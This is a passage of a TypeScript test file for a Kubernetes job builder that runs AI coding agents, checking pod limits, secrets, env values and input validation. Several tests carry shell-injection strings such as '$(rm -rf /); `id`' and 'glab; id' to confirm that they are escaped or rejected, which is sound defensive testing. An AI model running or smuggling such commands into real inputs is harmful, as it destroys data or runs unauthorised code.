import type { V1Job } from '@kubernetes/client-node';
import { describe, expect, it } from 'vitest';
import { BUILTIN_AGENT_PACKAGES } from '../../src/providers/builtin';
import {
  buildRunJob,
  BROKER_CA_KEY,
  BROKER_CA_PATH,
  BROKER_PROXY_URL_KEY,
  buildSetupTestJob,
  fitsSecret,
  GATEWAY_SHARED_DIR,
  gatewaySharedVolume,
  NETWORK_POLICY_KEY,
  ProjectEnvClashError,
  RUN_DIR,
  runPodConfigFrom,
  runPodReservation,
  setupTestReservation,
  SETUP_CONTAINER,
  type LockedPodInput,
  type ProjectEnvInput,
  type RunJobInput,
  type SetupTestJobInput,
} from '../../src/kube/job-spec';
import { cpuQuantityToMillicores, memoryQuantityToMiB } from '../../src/kube/job-spec';

const RUN = '11111111-1111-4111-8111-111111111111';
const ORG = '22222222-2222-4222-8222-222222222222';
const PROJECT = '33333333-3333-4333-8333-333333333333';

const input = (over: Partial<RunJobInput> = {}): RunJobInput => ({
  runId: RUN,
  orgId: ORG,
  projectId: PROJECT,
  image: 'agentdesk/runner-claude:poc',
  prompt: 'Use the skill "fix" on issue #1 in dev/demo.\n$(rm -rf /); `id`',
  checkoutRef: 'main',
  credentialEnvKeys: ['CLAUDE_CODE_OAUTH_TOKEN'],
  gitUsername: 'x-access-token',
  gitHost: 'fake.invalid',
  cliTokenEnvName: 'GH_TOKEN',
  maxTurns: 30,
  agentEnv: [
    { name: 'AGENT', value: 'claude' },
    { name: 'AGENT_MODEL', value: 'claude-opus-4-1' },
    { name: 'ANTHROPIC_MODEL', value: 'claude-opus-4-1' },
  ],
  deadlineSeconds: 1800,
  resume: false,
  botName: 'agentdesk[bot]',
  botEmail: 'bot@example.invalid',
  author: { name: 'alice', email: '42+alice@users.noreply.github.com', authorizedBy: 'alice' },
  setupTimeoutSeconds: 600,
  setupScript: null,
  pod: {
    cpuRequest: '500m',
    cpuLimit: '2',
    memoryRequest: '1Gi',
    memoryLimit: '4Gi',
    ephemeralStorageLimit: '4Gi',
    workspaceSizeLimit: '2Gi',
  },
  ...over,
});

describe('pod total limits (admission)', () => {
  // What the cluster admits: the larger of (containers + native sidecars) and the biggest plain init container.
  const totalLimits = (job: V1Job) => {
    const pod = job.spec?.template.spec;
    const sum = { cpuMillicores: 0, memoryMiB: 0 };
    let initMax = { cpuMillicores: 0, memoryMiB: 0 };
    const of = (c: { resources?: { limits?: Record<string, string> } }) => ({
      cpuMillicores: cpuQuantityToMillicores(String(c.resources?.limits?.cpu ?? '0')),
      memoryMiB: memoryQuantityToMiB(String(c.resources?.limits?.memory ?? '0')),
    });
    for (const c of [
      ...(pod?.containers ?? []),
      ...(pod?.initContainers ?? []).filter((i) => i.restartPolicy === 'Always'),
    ]) {
      sum.cpuMillicores += of(c).cpuMillicores;
      sum.memoryMiB += of(c).memoryMiB;
    }
    for (const c of (pod?.initContainers ?? []).filter((i) => i.restartPolicy !== 'Always')) {
      const l = of(c);
      initMax = {
        cpuMillicores: Math.max(initMax.cpuMillicores, l.cpuMillicores),
        memoryMiB: Math.max(initMax.memoryMiB, l.memoryMiB),
      };
    }
    return {
      cpuMillicores: Math.max(sum.cpuMillicores, initMax.cpuMillicores),
      memoryMiB: Math.max(sum.memoryMiB, initMax.memoryMiB),
    };
  };
  const size = { cpuMillicores: 1500, memoryMiB: 3000 };

  it('pod total limits equal the reservation for a fresh run', () => {
    expect(totalLimits(buildRunJob(input({ runnerSize: size })))).toEqual(
      runPodReservation(input({ runnerSize: size })),
    );
  });

  it('pod total limits equal the reservation for a resumed run', () => {
    expect(totalLimits(buildRunJob(input({ resume: true, runnerSize: size })))).toEqual(
      runPodReservation(input({ runnerSize: size })),
    );
  });

  it('pod total limits equal the reservation for a setup test', () => {
    const job = buildSetupTestJob({ ...setupInput(), runnerSize: size });
    expect(totalLimits(job)).toEqual(setupTestReservation(input().pod, size));
    expect(totalLimits(buildSetupTestJob(setupInput()))).toEqual(setupTestReservation(input().pod));
  });

  it('a run pod has one container and no init container', () => {
    const pod = buildRunJob(input()).spec?.template.spec;
    expect(pod?.containers).toHaveLength(1);
    expect(pod?.initContainers).toBeUndefined();
    expect(JSON.stringify(pod)).not.toContain('credential-proxy');
  });
});

describe('buildSetupTestJob agent', () => {
  const agentOf = (job: V1Job) => (job.spec?.template.spec?.containers[0]?.env ?? []).filter((e) => e.name === 'AGENT');

  it('passes the agent of the plugin step to every container, and leaves AGENT unset without one', () => {
    const job = buildSetupTestJob({ ...setupInput(), script: 'make setup', agent: 'codex' });
    const pod = job.spec?.template.spec;
    expect(agentOf(job)).toEqual([{ name: 'AGENT', value: 'codex' }]);
    expect(pod?.initContainers?.[0]?.env).toContainEqual({ name: 'AGENT', value: 'codex' });
    expect(agentOf(buildSetupTestJob(setupInput()))).toEqual([]);
  });
});

describe('buildRunJob', () => {
  it('passes the setup timeout as an env value', () => {
    const env = buildRunJob(input()).spec?.template.spec?.containers[0]?.env ?? [];
    expect(env).toContainEqual({ name: 'SETUP_TIMEOUT_SECONDS', value: '600' });
  });

  it('SETUP_SCRIPT is present iff the script is non-empty, byte for byte', () => {
    const envOf = (setupScript: string | null) =>
      buildRunJob(input({ setupScript })).spec?.template.spec?.containers[0]?.env ?? [];
    expect(envOf(null).some((e) => e.name === 'SETUP_SCRIPT')).toBe(false);
    expect(envOf('').some((e) => e.name === 'SETUP_SCRIPT')).toBe(false);
    const body = 'echo "héllo ✓"\r\nnpm ci $(id)';
    expect(envOf(body)).toContainEqual({ name: 'SETUP_SCRIPT', value: 'echo "héllo ✓"\r\nnpm ci $$(id)' });
  });

  it('has the key fields of the run Job', () => {
    const job = buildRunJob(input());
    const labels = { 'agentdesk/run-id': RUN, 'agentdesk/project-id': PROJECT, 'agentdesk/org-id': ORG };
    expect(job.metadata?.name).toBe(`run-${RUN}`);
    expect(job.metadata?.labels).toMatchObject(labels);
    expect(job.spec?.activeDeadlineSeconds).toBe(1920);
    expect(job.spec?.backoffLimit).toBe(0);
    expect(job.spec?.ttlSecondsAfterFinished).toBe(3600);
    const pod = job.spec?.template.spec;
    expect(job.spec?.template.metadata?.labels).toMatchObject(labels);
    expect(pod?.restartPolicy).toBe('Never');
    expect(pod?.automountServiceAccountToken).toBe(false);
    expect(pod?.securityContext).toMatchObject({
      runAsNonRoot: true,
      runAsUser: 10001,
      runAsGroup: 10001,
      seccompProfile: { type: 'RuntimeDefault' },
    });
    const c = pod?.containers[0];
    expect(c?.name).toBe('agent');
    expect(c?.image).toBe('agentdesk/runner-claude:poc');
    expect(c?.securityContext).toMatchObject({
      allowPrivilegeEscalation: false,
      runAsNonRoot: true,
      runAsUser: 10001,
      capabilities: { drop: ['ALL'] },
    });
    expect(c?.envFrom).toBeUndefined();
    expect(c?.resources).toEqual({
      requests: { cpu: '500m', memory: '1Gi' },
      limits: { cpu: '2', memory: '4Gi', 'ephemeral-storage': '4Gi' },
    });
    expect(pod?.volumes).toEqual([
      { name: 'workspace', persistentVolumeClaim: { claimName: `run-${RUN}` } },
      {
        name: 'workspace-token',
        secret: { secretName: `run-${RUN}`, items: [{ key: 'workspace-token', path: 'token' }], defaultMode: 0o440 },
      },
      { name: 'agentdesk-run', emptyDir: { medium: 'Memory', sizeLimit: '1Mi' } },
    ]);
    expect(c?.volumeMounts).toEqual([
      { name: 'workspace', mountPath: '/workspace' },
      { name: 'workspace-token', mountPath: '/var/run/agentdesk/workspace-token', readOnly: true },
      { name: 'agentdesk-run', mountPath: '/run/agentdesk' },
    ]);
    expect(pod?.nodeSelector).toBeUndefined();
    expect(pod?.tolerations).toBeUndefined();
    expect(pod?.runtimeClassName).toBeUndefined();
  });

  it('takes secrets from explicit keys (no envFrom), so the workspace token never becomes an env var', () => {
    const env = buildRunJob(input()).spec?.template.spec?.containers[0]?.env ?? [];
    const fromSecret = env.filter((e) => e.valueFrom?.secretKeyRef).map((e) => e.valueFrom?.secretKeyRef);
    expect(fromSecret).toEqual([
      { name: `run-${RUN}`, key: 'REPO_CLONE_URL' },
      { name: `run-${RUN}`, key: 'CLAUDE_CODE_OAUTH_TOKEN' },
    ]);
    expect(env.filter((e) => e.valueFrom).map((e) => e.name)).toEqual(['REPO_CLONE_URL', 'CLAUDE_CODE_OAUTH_TOKEN']);
    expect(JSON.stringify(env)).not.toContain('"workspace-token"');
  });

  it('points the runner at the mounted token file and the git username', () => {
    const env = buildRunJob(input()).spec?.template.spec?.containers[0]?.env ?? [];
    expect(env).toContainEqual({
      name: 'AGENTDESK_TOKEN_FILE',
      value: '/var/run/agentdesk/workspace-token/token',
    });
    expect(env).toContainEqual({ name: 'AGENTDESK_GIT_USERNAME', value: 'x-access-token' });
  });

  it('scopes the git credential to the code host and names the CLI token variable', () => {
    for (const job of [buildRunJob(input()), buildSetupTestJob(setupInput())]) {
      const env = job.spec?.template.spec?.containers[0]?.env ?? [];
      expect(env).toContainEqual({ name: 'AGENTDESK_GIT_HOST', value: 'fake.invalid' });
      expect(env).toContainEqual({ name: 'AGENTDESK_CLI_TOKEN_ENV', value: 'GH_TOKEN' });
    }
  });

  it('points the runner state dir at the agent home on the volume, where the entrypoint writes the baseline', () => {
    for (const resume of [false, true]) {
      const env = buildRunJob(input({ resume })).spec?.template.spec?.containers[0]?.env ?? [];
      const get = (n: string) => env.find((e) => e.name === n)?.value;
      expect(get('AGENTDESK_STATE_DIR')).toBe(`${get('HOME')}/.agentdesk`);
    }
  });

  it('passes the prompt and other values only as env values (no command, no shell)', () => {
    const job = buildRunJob(input());
    const c = job.spec?.template.spec?.containers[0];
    expect(c?.command).toBeUndefined();
    expect(c?.args).toBeUndefined();
    const env = Object.fromEntries((c?.env ?? []).map((e) => [e.name, e.value]));
    expect((c?.env ?? []).filter((e) => e.value === undefined && !e.valueFrom)).toEqual([]);
    expect(env).toEqual({
      CHECKOUT_REF: 'main',
      PROMPT: 'Use the skill "fix" on issue #1 in dev/demo.\n$$(rm -rf /); `id`',
      HOME: '/workspace/home',
      AGENTDESK_STATE_DIR: '/workspace/home/.agentdesk',
      BOT_NAME: 'agentdesk[bot]',
      BOT_EMAIL: 'bot@example.invalid',
      MAX_TURNS: '30',
      RUN_AUTHOR_NAME: 'alice',
      RUN_AUTHOR_EMAIL: '42+alice@users.noreply.github.com',
      AGENT: 'claude',
      AGENT_MODEL: 'claude-opus-4-1',
      ANTHROPIC_MODEL: 'claude-opus-4-1',
      AGENTDESK_RUNNER_TOOLS: '[]',
      AGENTDESK_COMMENT_ID_SHAPES: '[]',
      AGENTDESK_CHANGE_REQUEST_COMMANDS: '[]',
      SETUP_TIMEOUT_SECONDS: '600',
      AGENTDESK_TOKEN_FILE: '/var/run/agentdesk/workspace-token/token',
      AGENTDESK_GIT_USERNAME: 'x-access-token',
      AGENTDESK_GIT_HOST: 'fake.invalid',
      AGENTDESK_CLI_TOKEN_ENV: 'GH_TOKEN',
    });
    // The repo URL comes from the Secret, never from a literal env value.
    const repoUrl = (c?.env ?? []).find((e) => e.name === 'REPO_CLONE_URL');
    expect(repoUrl?.value).toBeUndefined();
    expect(repoUrl?.valueFrom?.secretKeyRef?.key).toBe('REPO_CLONE_URL');
  });

  it('keeps the workspace on a per-run claim: no emptyDir, no subPath, HOME on the volume', () => {
    const pod = buildRunJob(input()).spec?.template.spec;
    const workspace = pod?.volumes?.find((v) => v.name === 'workspace');
    expect(workspace).toEqual({ name: 'workspace', persistentVolumeClaim: { claimName: `run-${RUN}` } });
    expect(JSON.stringify(workspace)).not.toContain('emptyDir');
    expect(pod?.containers[0]?.volumeMounts?.some((m) => m.subPath !== undefined)).toBe(false);
    expect(pod?.containers[0]?.env).toContainEqual({ name: 'HOME', value: '/workspace/home' });
  });

  it('resume mode sets RUN_MODE=resume and drops the prompt, checkout, setup env', () => {
    const env =
      buildRunJob(input({ resume: true, setupScript: 'npm ci' })).spec?.template.spec?.containers[0]?.env ?? [];
    const names = env.map((e) => e.name);
    expect(env).toContainEqual({ name: 'RUN_MODE', value: 'resume' });
    for (const gone of ['PROMPT', 'CHECKOUT_REF', 'SETUP_SCRIPT']) expect(names).not.toContain(gone);
    expect(env).toContainEqual({ name: 'HOME', value: '/workspace/home' });
  });

  it('adds RESUME_NOTE on a resume only, as a plain env value', () => {
    const note = 'x "y" $(z)';
    const envOf = (o: Partial<RunJobInput>) => buildRunJob(input(o)).spec?.template.spec?.containers[0]?.env ?? [];
    expect(envOf({ resume: true, resumeNote: note })).toContainEqual({ name: 'RESUME_NOTE', value: 'x "y" $$(z)' });
    expect(envOf({ resume: true }).map((e) => e.name)).not.toContain('RESUME_NOTE');
    expect(envOf({ resume: false, resumeNote: note }).map((e) => e.name)).not.toContain('RESUME_NOTE');
  });

  it('the pod gets no RUN_AUTHORIZED_BY', () => {
    for (const resume of [false, true]) {
      const env = buildRunJob(input({ resume })).spec?.template.spec?.containers[0]?.env ?? [];
      expect(env.map((e) => e.name)).not.toContain('RUN_AUTHORIZED_BY');
    }
  });

  it('a resume with continueTask sets RUN_CONTINUE=1 and no RESUME_NOTE', () => {
    const env =
      buildRunJob(input({ resume: true, continueTask: true, resumeNote: 'note' })).spec?.template.spec?.containers[0]
        ?.env ?? [];
    expect(env).toContainEqual({ name: 'RUN_CONTINUE', value: '1' });
    expect(env.map((e) => e.name)).not.toContain('RESUME_NOTE');
  });

  it('a new Job has no RUN_CONTINUE and a deadline of the limit plus 120', () => {
    const job = buildRunJob(input({ deadlineSeconds: 3600, continueTask: true }));
    expect(job.spec?.template.spec?.containers[0]?.env?.map((e) => e.name)).not.toContain('RUN_CONTINUE');
    expect(job.spec?.activeDeadlineSeconds).toBe(3720);
  });

  it('passes the run author as env values on a fresh run and on a resume', () => {
    for (const resume of [false, true]) {
      const env = buildRunJob(input({ resume })).spec?.template.spec?.containers[0]?.env ?? [];
      expect(env).toContainEqual({ name: 'RUN_AUTHOR_NAME', value: 'alice' });
      expect(env).toContainEqual({ name: 'RUN_AUTHOR_EMAIL', value: '42+alice@users.noreply.github.com' });
      // The bot stays for the Co-Authored-By trailer.
      expect(env).toContainEqual({ name: 'BOT_NAME', value: 'agentdesk[bot]' });
    }
  });

  it('keeps an odd author name a literal env value, never part of a command', () => {
    const name = 'a$(touch x)';
    const job = buildRunJob(input({ author: { name, email: 'e@x.invalid', authorizedBy: name } }));
    const c = job.spec?.template.spec?.containers[0];
    expect(c?.env).toContainEqual({ name: 'RUN_AUTHOR_NAME', value: 'a$$(touch x)' });
    expect(JSON.stringify({ command: c?.command, args: c?.args })).not.toContain('touch');
  });

  it('a normal run has no RUN_MODE', () => {
    const env = buildRunJob(input()).spec?.template.spec?.containers[0]?.env ?? [];
    expect(env.some((e) => e.name === 'RUN_MODE')).toBe(false);
  });

  it('adds agentEnv entries in order (a $( is escaped), to fresh and resume Jobs', () => {
    const agentEnv = [
      { name: 'AGENT', value: 'claude' },
      { name: 'AGENT_MODEL', value: 'haiku' },
      { name: 'ANTHROPIC_BASE_URL', value: 'https://gw.example.com/a b$(x)' },
    ];
    for (const resume of [false, true]) {
      const env = buildRunJob(input({ resume, agentEnv })).spec?.template.spec?.containers[0]?.env ?? [];
      const at = env.findIndex((e) => e.name === 'AGENT');
      expect(env.slice(at, at + 3)).toEqual([
        ...agentEnv.slice(0, 2),
        { name: 'ANTHROPIC_BASE_URL', value: 'https://gw.example.com/a b$$(x)' },
      ]);
    }
  });

  it('has no ANTHROPIC_BASE_URL unless agentEnv carries it', () => {
    for (const resume of [false, true]) {
      const env = buildRunJob(input({ resume })).spec?.template.spec?.containers[0]?.env ?? [];
      expect(env.map((e) => e.name)).not.toContain('ANTHROPIC_BASE_URL');
    }
  });

  it('a model from agentEnv is always set on the container', () => {
    for (const resume of [false, true]) {
      const env = buildRunJob(input({ resume })).spec?.template.spec?.containers[0]?.env ?? [];
      expect(env).toContainEqual({ name: 'AGENT_MODEL', value: 'claude-opus-4-1' });
    }
  });

  it('adds no model env of its own when agentEnv is empty', () => {
    const env = buildRunJob(input({ agentEnv: [] })).spec?.template.spec?.containers[0]?.env ?? [];
    expect(env.map((e) => e.name)).not.toContain('ANTHROPIC_MODEL');
  });

  it('omits MAX_TURNS when unset', () => {
    const job = buildRunJob(input({ maxTurns: null }));
    const env = job.spec?.template.spec?.containers[0]?.env ?? [];
    expect(env.map((e) => e.name)).not.toContain('MAX_TURNS');
  });

  it('sets the deadline to the limit plus 120 s with no cap, up to 7 days (ADR 0108)', () => {
    expect(buildRunJob(input({ deadlineSeconds: 9999 })).spec?.activeDeadlineSeconds).toBe(10119);
    expect(buildRunJob(input({ deadlineSeconds: 604800 })).spec?.activeDeadlineSeconds).toBe(604920);
  });

  it('never sets a deadline below one second', () => {
    expect(buildRunJob(input({ deadlineSeconds: 0 })).spec?.activeDeadlineSeconds).toBe(121);
  });

  it('adds nodeSelector, tolerations and runtimeClassName when configured', () => {
    const job = buildRunJob(
      input({
        pod: {
          ...input().pod,
          nodeSelector: { pool: 'runs' },
          tolerations: [{ key: 'runs', operator: 'Exists', effect: 'NoSchedule' }],
          runtimeClassName: 'gvisor',
        },
      }),
    );
    const pod = job.spec?.template.spec;
    expect(pod?.nodeSelector).toEqual({ pool: 'runs' });
    expect(pod?.tolerations).toEqual([{ key: 'runs', operator: 'Exists', effect: 'NoSchedule' }]);
    expect(pod?.runtimeClassName).toBe('gvisor');
  });

  it('gives the pod its own user namespace only when configured', () => {
    expect(buildRunJob(input()).spec?.template.spec?.hostUsers).toBeUndefined();
    const job = buildRunJob(input({ pod: { ...input().pod, userNamespace: true } }));
    expect(job.spec?.template.spec?.hostUsers).toBe(false);
  });

  it('runPodConfigFrom maps RUN_POD_* config', () => {
    expect(
      runPodConfigFrom({
        RUN_POD_CPU_REQUEST: '1',
        RUN_POD_CPU_LIMIT: '3',
        RUN_POD_MEMORY_REQUEST: '2Gi',
        RUN_POD_MEMORY_LIMIT: '5Gi',
        RUN_POD_EPHEMERAL_STORAGE_LIMIT: '6Gi',
        RUN_POD_WORKSPACE_SIZE_LIMIT: '3Gi',
        RUN_POD_NODE_SELECTOR: undefined,
        RUN_POD_TOLERATIONS: undefined,
        RUN_POD_RUNTIME_CLASS: 'kata',
        RUN_POD_USER_NAMESPACE: false,
      }),
    ).toEqual({
      cpuRequest: '1',
      cpuLimit: '3',
      memoryRequest: '2Gi',
      memoryLimit: '5Gi',
      ephemeralStorageLimit: '6Gi',
      workspaceSizeLimit: '3Gi',
      runtimeClassName: 'kata',
    });
    expect(
      runPodConfigFrom({
        RUN_POD_CPU_REQUEST: '1',
        RUN_POD_CPU_LIMIT: '3',
        RUN_POD_MEMORY_REQUEST: '2Gi',
        RUN_POD_MEMORY_LIMIT: '5Gi',
        RUN_POD_EPHEMERAL_STORAGE_LIMIT: '6Gi',
        RUN_POD_WORKSPACE_SIZE_LIMIT: '3Gi',
        RUN_POD_NODE_SELECTOR: undefined,
        RUN_POD_TOLERATIONS: undefined,
        RUN_POD_RUNTIME_CLASS: undefined,
        RUN_POD_USER_NAMESPACE: true,
      }).userNamespace,
    ).toBe(true);
  });
});

describe('runner tools in the run Job', () => {
  const SHA = 'a'.repeat(64);
  const tool = (over: Record<string, unknown> = {}) => ({
    name: 'glab',
    version: '1.50.0',
    tokenEnv: 'GITLAB_TOKEN',
    artifacts: [
      { arch: 'amd64' as const, url: 'https://example.invalid/glab-amd64.tar.gz', sha256: SHA },
      { arch: 'arm64' as const, url: 'https://example.invalid/glab-arm64.tar.gz', sha256: SHA },
    ],
    ...over,
  });
  const envOf = (job: V1Job) => job.spec?.template.spec?.containers[0]?.env ?? [];

  it('runnerTools land in AGENTDESK_RUNNER_TOOLS as validated JSON', () => {
    const tools = [tool()];
    const entry = envOf(buildRunJob(input({ runnerTools: tools }))).find((e) => e.name === 'AGENTDESK_RUNNER_TOOLS');
    expect(JSON.parse(entry?.value ?? 'null')).toEqual(tools);
  });

  it('no runnerTools means an empty list', () => {
    const entry = envOf(buildRunJob(input())).find((e) => e.name === 'AGENTDESK_RUNNER_TOOLS');
    expect(entry?.value).toBe('[]');
  });

  it('token names: code plugin and tools, no repeats, also on resume', () => {
    const tools = [tool(), tool({ name: 'gh', tokenEnv: 'GH_TOKEN' }), tool({ name: 'lab' })];
    for (const resume of [false, true]) {
      const env = envOf(buildRunJob(input({ resume, runnerTools: tools })));
      expect(env).toContainEqual({ name: 'AGENTDESK_CLI_TOKEN_ENV', value: 'GH_TOKEN,GITLAB_TOKEN' });
    }
  });

  it("token names: a project secret with a tool's token name is refused", () => {
    for (const resume of [false, true]) {
      for (const projectEnv of [
        { plain: [], secretNames: ['GITLAB_TOKEN'] },
        { plain: [{ name: 'GITLAB_TOKEN', value: 'v' }], secretNames: [] },
      ]) {
        const build = () => buildRunJob(input({ resume, runnerTools: [tool()], projectEnv }));
        expect(build).toThrow(ProjectEnvClashError);
        expect(build).toThrow('GITLAB_TOKEN');
      }
    }
    const setup = () =>
      buildRunJob(
        input({
          runnerTools: [tool()],
          setupScript: 'true',
          setupOnlySecrets: [{ name: 'GITLAB_TOKEN', key: 'setup-only-0' }],
        }),
      );
    expect(setup).toThrow(ProjectEnvClashError);
  });

  it('a tool name with a shell metacharacter throws', () => {
    for (const name of ['glab; id', '$(id)', 'Glab', '-glab', '', 'a'.repeat(33)]) {
      expect(() => buildRunJob(input({ runnerTools: [tool({ name })] }))).toThrow();
    }
  });

  it('a bad version, token env name or sha256 throws', () => {
    expect(() => buildRunJob(input({ runnerTools: [tool({ version: '1.0 && id' })] }))).toThrow();
    expect(() => buildRunJob(input({ runnerTools: [tool({ tokenEnv: 'gitlab_token' })] }))).toThrow();
    const bad = [{ arch: 'amd64' as const, url: 'https://example.invalid/x.tar.gz', sha256: 'abc' }];
    expect(() => buildRunJob(input({ runnerTools: [tool({ artifacts: bad })] }))).toThrow();
  });

  it('an http URL throws', () => {
    const bad = [{ arch: 'amd64' as const, url: 'http://example.invalid/x.tar.gz', sha256: SHA }];
    expect(() => buildRunJob(input({ runnerTools: [tool({ artifacts: bad })] }))).toThrow();
  });

  it('no ticket or comment text reaches env or args', () => {
    const text = 'TICKET-TEXT-MARKER';
    const job = buildRunJob(input({ runnerTools: [tool()], prompt: text }));
    const c = job.spec?.template.spec?.containers[0];
    const tools = envOf(job).find((e) => e.name === 'AGENTDESK_RUNNER_TOOLS');
    expect(tools?.value).not.toContain(text);
    expect(JSON.stringify(c?.args ?? [])).not.toContain(text);
    expect(JSON.stringify(c?.command ?? [])).not.toContain(text);
  });

  it('board credentials never enter the pod Secret', () => {
    const job = buildRunJob(input({ runnerTools: [tool()] }));
    const env = envOf(job);
    expect(env.some((e) => e.name === 'GITLAB_TOKEN')).toBe(false);
    expect(JSON.stringify(job)).not.toContain('"key":"GITLAB_TOKEN"');
  });
});

describe('comment commands in the run Job', () => {
  const commands = [{ words: ['hosty', 'pr', 'comment'], notWith: ['--web'] }];
  const envOf = (over: Partial<RunJobInput>) => buildRunJob(input(over)).spec?.template.spec?.containers[0]?.env ?? [];
  const valueOf = (over: Partial<RunJobInput>) =>
    envOf(over).find((e) => e.name === 'AGENTDESK_COMMENT_COMMANDS')?.value;

  it.each([false, true])('comment commands: set when passed (resume %s)', (resume) => {
    expect(JSON.parse(valueOf({ resume, commentCommands: commands }) ?? 'null')).toEqual(commands);
  });

  it.each([false, true])('comment commands: absent when not passed (resume %s)', (resume) => {
    expect(envOf({ resume }).map((e) => e.name)).not.toContain('AGENTDESK_COMMENT_COMMANDS');
  });

  it('comment commands: an invalid one throws before a spec is built', () => {
    expect(() => buildRunJob(input({ commentCommands: [{ words: [] }] }))).toThrow();
  });
});

describe('AGENTDESK_COMMENT_ID_SHAPES in the run Job', () => {
  const shapes = [
    { kind: 'link' as const, pattern: '/issues/\\d+#issuecomment-(\\d+)' },
    { kind: 'json' as const, field: 'id', whenKey: 'html_url' },
  ];
  const valueOf = (over: Partial<RunJobInput>) =>
    (buildRunJob(input(over)).spec?.template.spec?.containers[0]?.env ?? []).find(
      (e) => e.name === 'AGENTDESK_COMMENT_ID_SHAPES',
    )?.value;

  it('AGENTDESK_COMMENT_ID_SHAPES carries the validated shapes on a fresh pod', () => {
    expect(JSON.parse(valueOf({ commentIdShapes: shapes }) ?? 'null')).toEqual(shapes);
  });

  it('AGENTDESK_COMMENT_ID_SHAPES carries the validated shapes on a resume pod', () => {
    expect(JSON.parse(valueOf({ resume: true, commentIdShapes: shapes }) ?? 'null')).toEqual(shapes);
  });

  it('AGENTDESK_COMMENT_ID_SHAPES is an empty list when there are none', () => {
    expect(valueOf({})).toBe('[]');
    expect(valueOf({ resume: true })).toBe('[]');
  });

  it('AGENTDESK_COMMENT_ID_SHAPES with an invalid shape throws', () => {
    const bad = [{ kind: 'link', pattern: '(a)(b)' }] as unknown as RunJobInput['commentIdShapes'];
    expect(() => buildRunJob(input({ commentIdShapes: bad }))).toThrow();
  });

  it('AGENTDESK_COMMENT_ID_SHAPES holds no ticket, comment or prompt text', () => {
    expect(valueOf({ commentIdShapes: shapes, prompt: 'TICKET-TEXT-MARKER' })).not.toContain('TICKET-TEXT-MARKER');
  });
});

describe('runner size in the run Job', () => {
  const resourcesOf = (over: Partial<RunJobInput>) =>
    buildRunJob(input(over)).spec?.template.spec?.containers[0]?.resources;

  it('limits equal the runner size and requests are min(env request, size)', () => {
    // env request is 500m / 1Gi: a bigger size keeps the env request, a smaller size caps it.
    expect(resourcesOf({ runnerSize: { cpuMillicores: 3000, memoryMiB: 8192 } })).toEqual({
      requests: { cpu: '500m', memory: '1Gi' },
      limits: { cpu: '3', memory: '8Gi', 'ephemeral-storage': '4Gi' },
    });
    expect(resourcesOf({ runnerSize: { cpuMillicores: 250, memoryMiB: 512 } })).toEqual({
      requests: { cpu: '250m', memory: '512Mi' },
      limits: { cpu: '250m', memory: '512Mi', 'ephemeral-storage': '4Gi' },
    });
  });

  it('a null runner size uses the RUN_POD_* defaults', () => {
    expect(resourcesOf({ runnerSize: null })).toEqual(resourcesOf({}));
    expect(resourcesOf({ runnerSize: null })).toEqual({
      requests: { cpu: '500m', memory: '1Gi' },
      limits: { cpu: '2', memory: '4Gi', 'ephemeral-storage': '4Gi' },
    });
  });

  it('the gate reservation equals the pod limits (one function)', () => {
    expect(runPodReservation(input({ runnerSize: { cpuMillicores: 1500, memoryMiB: 3000 } }))).toEqual({
      cpuMillicores: 1500,
      memoryMiB: 3000,
    });
    expect(runPodReservation(input({ runnerSize: null }))).toEqual({ cpuMillicores: 2000, memoryMiB: 4096 });
    const limits = resourcesOf({ runnerSize: { cpuMillicores: 1500, memoryMiB: 3000 } })?.limits;
    expect(limits).toMatchObject({ cpu: '1500m', memory: '3000Mi' });
  });
});

const TEST_ID = '44444444-4444-4444-8444-444444444444';
const setupInput = (over: Partial<SetupTestJobInput> = {}): SetupTestJobInput => ({
  setupTestId: TEST_ID,
  orgId: ORG,
  projectId: PROJECT,
  image: 'agentdesk/runner-claude:poc',
  checkoutRef: 'main',
  script: 'npm ci',
  setupTimeoutSeconds: 600,
  botName: 'agentdesk[bot]',
  botEmail: 'bot@example.invalid',
  gitUsername: 'x-access-token',
  gitHost: 'fake.invalid',
  cliTokenEnvName: 'GH_TOKEN',
  pod: input().pod,
  ...over,
});

describe('buildSetupTestJob', () => {
  it('shares securityContext, resources and mounts with buildRunJob', () => {
    const podOf = (j: ReturnType<typeof buildRunJob>) => j.spec?.template.spec;
    const run = podOf(buildRunJob(input({ pod: { ...input().pod, nodeSelector: { pool: 'runs' } } })));
    const test = podOf(buildSetupTestJob(setupInput({ pod: { ...input().pod, nodeSelector: { pool: 'runs' } } })));
    expect(test?.securityContext).toEqual(run?.securityContext);
    expect(test?.volumes?.find((v) => v.name === 'workspace-token')?.secret?.defaultMode).toBe(
      run?.volumes?.find((v) => v.name === 'workspace-token')?.secret?.defaultMode,
    );
    expect(test?.nodeSelector).toEqual(run?.nodeSelector);
    expect(test?.automountServiceAccountToken).toBe(false);
    // Same resources as a run, except the memory a setup test is held to (2Gi, whatever size a run gets).
    expect(test?.containers[0]?.resources).toEqual({
      ...run?.containers[0]?.resources,
      limits: { ...run?.containers[0]?.resources?.limits, memory: '2Gi' },
    });
    expect(test?.containers[0]?.securityContext).toEqual(run?.containers[0]?.securityContext);
    expect(test?.containers[0]?.volumeMounts).toEqual(run?.containers[0]?.volumeMounts);
    expect(test?.volumes?.find((v) => v.name === 'workspace-token')?.secret?.secretName).toBe(`setup-test-${TEST_ID}`);
  });

  it('limits a setup-test pod to 2Gi of memory whatever size a run gets, and keeps the run CPU limit', () => {
    const pod = buildSetupTestJob(setupInput()).spec?.template.spec;
    expect(input().pod.memoryLimit).toBe('4Gi');
    expect(pod?.containers[0]?.resources?.limits).toMatchObject({ cpu: '2', memory: '2Gi' });
    expect(setupTestReservation(input().pod)).toEqual({ cpuMillicores: 2000, memoryMiB: 2048 });
  });

  it('gives a setup-test pod the size of the runner it tests, and reserves the same', () => {
    const runnerSize = { cpuMillicores: 3000, memoryMiB: 6144 };
    const pod = buildSetupTestJob({ ...setupInput(), runnerSize }).spec?.template.spec;
    expect(pod?.containers[0]?.resources?.limits).toMatchObject({ cpu: '3', memory: '6Gi' });
    expect(setupTestReservation(input().pod, runnerSize)).toEqual(runnerSize);
    expect(setupTestReservation(input().pod, null)).toEqual({ cpuMillicores: 2000, memoryMiB: 2048 });
  });

  it('mounts the in-memory /run/agentdesk volume in run and setup-test pods', () => {
    expect(RUN_DIR).toBe('/run/agentdesk');
    for (const job of [buildRunJob(input()), buildSetupTestJob(setupInput())]) {
      const pod = job.spec?.template.spec;
      expect(pod?.volumes).toContainEqual({ name: 'agentdesk-run', emptyDir: { medium: 'Memory', sizeLimit: '1Mi' } });
